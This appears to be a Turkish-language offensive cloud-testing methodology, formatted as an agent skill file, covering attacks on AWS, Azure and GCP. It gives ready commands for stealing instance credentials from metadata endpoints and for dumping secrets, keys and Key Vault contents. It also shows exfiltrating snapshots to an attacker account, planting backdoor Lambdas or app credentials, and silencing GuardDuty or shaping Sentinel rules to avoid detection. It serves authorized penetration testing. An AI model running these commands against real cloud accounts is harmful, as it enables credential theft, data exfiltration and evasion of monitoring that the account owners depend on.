---
name: offensive-cloud
description: "Bulut güvenlik saldırı metodolojisi; AWS, Azure ve GCP'yi kapsar. İçerik: credential hasadı (IMDS, ~/.aws, env değişkenleri, sızan CI secret'ları, instance rolleri), buluta özel araçlarla sayım (pacu, ScoutSuite, Prowler, ROADtools, gcp_enum), yetki yükseltme yolları (IAM PassRole, AssumeRole zincirleri, Lambda/Functions yetki çekişi, Azure Owner-on-self, GCP serviceAccountTokenCreator), kalıcılık teknikleri (IAM kullanıcı/key oluşturma, AAD app registration, GCP svc account key oluşturma, EventBridge/Logic Apps arka kapıları), veri sızdırma (S3/Blob/GCS, snapshot paylaşımı, RDS/CosmosDB/Cloud SQL exfil), bulut-native yanal hareket (cross-account assume, Azure AD çok kiracılılık, GCP project hierarchy), serverless saldırıları (Lambda env değişkenleri, layer hijack, Step Functions), bulut-üzeri Kubernetes (EKS/AKS/GKE'ye özgü node ve AWS metadata yolları) ve CSPM atlatma (CloudTrail kör noktaları, GuardDuty sessize alma, Sentinel rule shaping). …"
---

# Bulut (AWS / Azure / GCP) — Ofansif Test Metodolojisi

## Hızlı Akış

1. Sahip olduğun bulut ve kimlik bağlamını belirle (user, role, service account, instance role)
2. Yazma işlemi yapmadan sayım yap — `aws sts get-caller-identity`, `az account show`, `gcloud auth list`
3. İzinleri bilinen yetki yükseltme primitifleriyle eşle (PassRole, Owner vb.)
4. Alarmlar çalmadan veriyi ve kalıcılık çapalarını bul
5. Rapor için kill chain'i zaman damgaları, kimlikler ve kaynaklarla belgele

---

## AWS

### Kimlik Keşfi

```bash
aws sts get-caller-identity
aws iam list-attached-user-policies --user-name $(aws sts get-caller-identity --query Arn --output text | awk -F/ '{print $NF}')
aws iam list-attached-role-policies --role-name <role>
aws iam simulate-principal-policy --policy-source-arn $(aws sts get-caller-identity --query Arn --output text) \
  --action-names "*"
```

### IMDS Credential Çalma

```bash
# IMDSv1 (legacy)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>

# IMDSv2 (modern, requires token)
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

SSRF'den IMDSv2, SSRF custom header ayarlamaya izin verdiğinde geçmişte erişilebilirdi. Modern AWS, `Host: 169.254.169.254` başlığı ve düzgün `PUT`-sonra-`GET` akışı olmadan SSRF'i reddeder — 2024+ SSRF, proxy custom header'ları yansıtmadıkça IMDSv2'yi nadiren verir.

### Yetki Yükseltme Yolları

| Yol | Gerekli İzin | Sonuç |
|------|---------------------|---------|
| `iam:PassRole` + `lambda:CreateFunction` | Oluşturduğun Lambda'ya herhangi bir rolü geç | O rolün kimliğiyle kod çalıştır |
| `iam:PassRole` + `ec2:RunInstances` | EC2 instance'ına herhangi bir rolü geç | IMDS → rol credential'ları |
| `iam:CreatePolicyVersion` + `iam:SetDefaultPolicyVersion` | Kendi policy'ini düzenle | Kendini yükselt |
| `iam:UpdateAssumeRolePolicy` | Ayrıcalıklı bir rol üzerinde | Kendini principal olarak ekle |
| `iam:CreateLoginProfile` (console profili olmayan kullanıcıda) | Konsol şifresi ata | Konsol erişimi |
| `iam:CreateAccessKey` (başka bir kullanıcıda) | Başkası adına key üret | Kalıcı erişim |
| `sts:AssumeRole` + ABAC rolüne `sts:TagSession` | Rol session tag'lere güveniyorsa | Tag tabanlı yükseltme |
| `cloudformation:CreateStack` + geniş yetkili rol | Herhangi bir servis aksiyonu çalıştır | Dolaylı keyfi izinler |
| `glue:UpdateDevEndpoint` | Glue endpoint'ine SSH key enjekte et | Glue rolü olarak kod çalıştırma |
| `ssm:SendCommand` herhangi bir instance'a | Instance'larda ve rollerinde RCE | Yanal hareket + yükseltme |

```bash
# Pacu — the tooling for AWS escalation
pacu
> import_keys default
> run iam__enum_permissions
> run iam__privesc_scan
```

### Cross-Account / Organization

```bash
# Find roles trusting the current account
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument!=null]'
# Then grep AssumeRolePolicyDocument.Statement for trusts to your account

# Org-wide (if Organizations access)
aws organizations list-accounts
aws organizations list-roots
```

### Veri Hedefleri

```bash
# S3
aws s3api list-buckets
aws s3 ls s3://<bucket> --recursive | head
aws s3api get-bucket-policy --bucket <bucket>

# Cross-region snapshot share (data exfil without S3)
aws ec2 modify-snapshot-attribute --snapshot-id snap-... \
  --attribute createVolumePermission \
  --create-volume-permission "Add=[{UserId=ATTACKER_ACCT}]"

# RDS snapshot share
aws rds modify-db-snapshot-attribute --db-snapshot-identifier mysnap \
  --attribute-name restore --values-to-add ATTACKER_ACCT

# Secrets Manager / Parameter Store
aws secretsmanager list-secrets
aws ssm get-parameters-by-path --path / --recursive --with-decryption
```

### Kalıcılık

```bash
# Cross-account SCP exemption via service-linked role
# AWS Config snapshot delivery channel rerouted to attacker bucket
aws configservice put-delivery-channel ...  # Rare but devastating

# EventBridge rule firing Lambda you control on every IAM change
# Backdoor: Lambda creates an access key for any new admin user
```

### Tespit Atlatma

- CloudTrail'i log file validation ile multi-region çalıştır — eşleşen izin varsa validation'ı devre dışı bırak
- GuardDuty bulguları, izin varsa `update-findings-feedback` ile sessizleştirilebilir (prod'da nadir)
- VPC Flow Logs yalnızca IP trafiğini yakalar; control-plane API çağrıları yalnızca CloudTrail'de görünür

---

## Azure

### Kimlik Keşfi

```bash
az account show
az ad signed-in-user show
az role assignment list --all --assignee $(az ad signed-in-user show --query id -o tsv)

# Microsoft Graph
az rest --method GET --uri "https://graph.microsoft.com/v1.0/me"
```

### IMDS

```bash
curl -H "Metadata:true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

### Yetki Yükseltme Yolları

| Yol | Gerekli Rol / İzin | Sonuç |
|------|---------------------------|---------|
| Kendinde/altında User Access Administrator | Kendine Owner ver | Subscription Owner |
| App Registration sahipliği | Sertifika/secret ekle, app-only token üret | Uygulamanın izinleri |
| Virtual Machine Contributor + KV'de Reader | MSI'lı VM'de komut çalıştır → KV | Secret'lar |
| RBAC'ta `*/write` içeren custom rol | Rol atamalarını düzenle | Kendini yükselt |
| Logic App contributor | Workflow'u düzenle → ayrıcalıklı aksiyon | Dolaylı herhangi bir aksiyon |
| Automation Account contributor | Run-As hesabı olan RunBook | RunAs kimliğiyle çalıştır |
| AAD `Application Administrator` | Uygulamayı yüksek yetkili role ata | Uygulama üzerinden bulut admin |
| AAD `Cloud Application Administrator` | Aynı, on-prem hariç | Bulut admin |
| AAD `Directory Synchronization Account` | AAD Connect üzerinden DCSync | Tüm on-prem hash'ler |
| Privileged Authentication Administrator | Global'ler için MFA / şifre sıfırla | Global Admin sıfırlama |

```bash
# ROADtools — the AAD enumeration toolkit
roadrecon auth -u user@tenant -p pass
roadrecon gather
roadrecon gui  # browse the gathered DB

# AzureHound for BloodHound integration
azurehound list -u user -p pass --tenant tenant.onmicrosoft.com
```

### Veri Hedefleri

```bash
# Storage account access keys (gold)
az storage account keys list -g RG -n SA

# Key Vault (per RBAC + access policies)
az keyvault secret list --vault-name myvault
az keyvault secret show --vault-name myvault -n cred

# Cosmos DB primary keys
az cosmosdb keys list -g RG -n acct

# SQL admin reset
az sql server ad-admin create -g RG -s server -u attacker@tenant -i <obj-id>
```

### Kalıcılık

```bash
# Add cert to existing privileged AAD application
az ad app credential reset --id <app-id> --append

# Conditional Access bypass: add own service principal to "trusted locations" / exclusions
# Custom rules to AAD Audit log retention
```

### Tespit Atlatma

- AAD Audit Log: tenant düzeyinde; Global Admin altından müdahale edilemez
- Microsoft Sentinel: Workbook / Analytics Rule yazma izni varsa kural şekillendirme
- Defender for Cloud: uyarı bastırma (suppression) kuralları

---

## GCP

### Kimlik Keşfi

```bash
gcloud auth list
gcloud projects list
gcloud iam service-accounts list
gcloud projects get-iam-policy $(gcloud config get-value project)
```

### IMDS

```bash
curl -H "Metadata-Flavor: Google" \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

### Yetki Yükseltme Yolları

| Yol | Gerekli İzin | Sonuç |
|------|---------------------|---------|
| SA üzerinde `iam.serviceAccountTokenCreator` | SA adına token üret | SA'nın izinleri |
| `iam.serviceAccountUser` + `compute.instances.create` | Yeni VM'e SA geçir | IMDS üzerinden SA olarak çalış |
| `iam.serviceAccountKeyAdmin` | Herhangi bir SA için JSON key oluştur | Kalıcı SA credential'ları |
| `cloudbuild.builds.create` | Build, Cloud Build SA olarak çalışır (çoğu zaman Editor) | Projede Editor |
| `deploymentmanager.deployments.create` | DM SA olarak çalışır (çoğu zaman Owner) | Owner |
| `cloudfunctions.functions.create` + actAs | Fonksiyona herhangi bir SA geçir | O SA olarak çalış |
| `dataflow.jobs.create` + actAs | Aynı desen | SA'nın izinleri |
| `iam.roles.update` (custom roller) | Sahip olduğun role izin ekle | Kendini yükselt |
| `resourcemanager.projects.setIamPolicy` | Kendine herhangi bir rolü ver | Owner |

```bash
# gcp_enum / gcp_scanner
git clone https://github.com/google/gcp_scanner
python gcp_scanner.py -k gcp.json -o out/

# Hunt for SA impersonation paths
gcloud iam service-accounts get-iam-policy <sa-email>
# Look for ServiceAccountTokenCreator on something you control
```

### Veri Hedefleri

```bash
# GCS buckets
gcloud storage ls
gsutil ls -L gs://bucket
gsutil iam get gs://bucket

# Cloud SQL
gcloud sql instances list
gcloud sql users list --instance <instance>

# Secret Manager
gcloud secrets list
gcloud secrets versions access latest --secret=<name>
```

### Proje / Klasör Üstüne Pivot

```bash
# Org-level perms?
gcloud organizations list
gcloud resource-manager folders list --organization <id>
gcloud projects list --filter="parent.id=<folder-id>"
```

---

## Bulutler Arası Desenler

### Pivot Olarak CI/CD

2024-2025'teki bulut ele geçirmelerinin çoğu CI token'ıyla başlıyor:
- Yanlış yapılandırılmış GitHub Actions OIDC → zayıf `sub` claim'li herhangi bir AWS rolünü assume et
- GitLab CI yanlış dala pushlandı → prod rolünü kazandı
- Env'de bulut credential'ları taşıyan Jenkins

OIDC trust policy claim'lerini dikkatlice test et:

```json
"Condition": {
  "StringLike": {
    "token.actions.githubusercontent.com:sub": "repo:org/*"
  }
}
```

### Snapshot ile Yanal Hareket (üçünde de çalışır)

Kurban VM/disk'inin snapshot'ını al → kontrollü bir hesap altında paylaş veya mount et → veriyi offline çıkar. Host düzeyindeki bariyerleri atlatır.

### Loglardaki Secret'lar

CloudTrail / Activity Log / Cloud Audit Logs bazen istek gövdelerini loglar. API key'leri POST eden SaaS entegrasyonlarına bak — audit loglarında bitebilir.

### Container Registry Zehirlenmesi

ECR/ACR/Artifact Registry — prod'un kullandığı bir tag'e push iznin varsa image'i değiştir. Asıl hata, tag'in değiştirilebilir olmasıdır (tag mutability).

---

## Araç Matrisi

| Araç | AWS | Azure | GCP | Kullanım |
|------|-----|-------|-----|-----|
| ScoutSuite | ✓ | ✓ | ✓ | Duruş (posture) denetimi |
| Prowler | ✓ | ✓ | ✓ | CIS/PCI kontrolleri |
| Pacu | ✓ |   |   | Ofansif framework |
| CloudGoat | ✓ |   |   | Zafiyetli lab |
| BloodHound + AzureHound |   | ✓ |   | Graf tabanlı yükseltme |
| ROADtools |   | ✓ |   | AAD keşif + offline analiz |
| MicroBurst |   | ✓ |   | PS tabanlı ofansif iş |
| Stormspotter |   | ✓ |   | MS'in kendi ofansif sayım aracı |
| gcp_scanner |   |   | ✓ | Token tabanlı keşif |
| GCPBucketBrute |   |   | ✓ | GCS bucket keşfi |

---

## Engagement Cheatsheet

```
[ ] sts/get-caller-identity, az account show, gcloud auth list
[ ] Enumerate effective permissions (simulate-principal-policy / get-iam-policy)
[ ] Map known privesc paths against current perms
[ ] Pacu/ROADtools/gcp_scanner full enumeration
[ ] Identify data crown jewels (S3/Blob/GCS, KV, secrets)
[ ] Test cross-account/tenant/project trust paths
[ ] Test CI/CD OIDC trust policies
[ ] Test backup/snapshot exfiltration paths
[ ] Document discovered identities, paths, and data with timestamps
[ ] Persistence demonstrated only with explicit authorization
```

---

## Önemli Kaynaklar

- AWS IAM izin referansı (boto3 docs)
- Azure RBAC yerleşik rolleri + aksiyon listesi
- GCP IAM izin referansı
- HackTricks Cloud — en yeni yollar için sürekli güncellenen referans
- "Pacu" framework dokümantasyonu — pacu.aws.cloud
- MITRE ATT&CK Bulut Matrisi
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/cloud.md
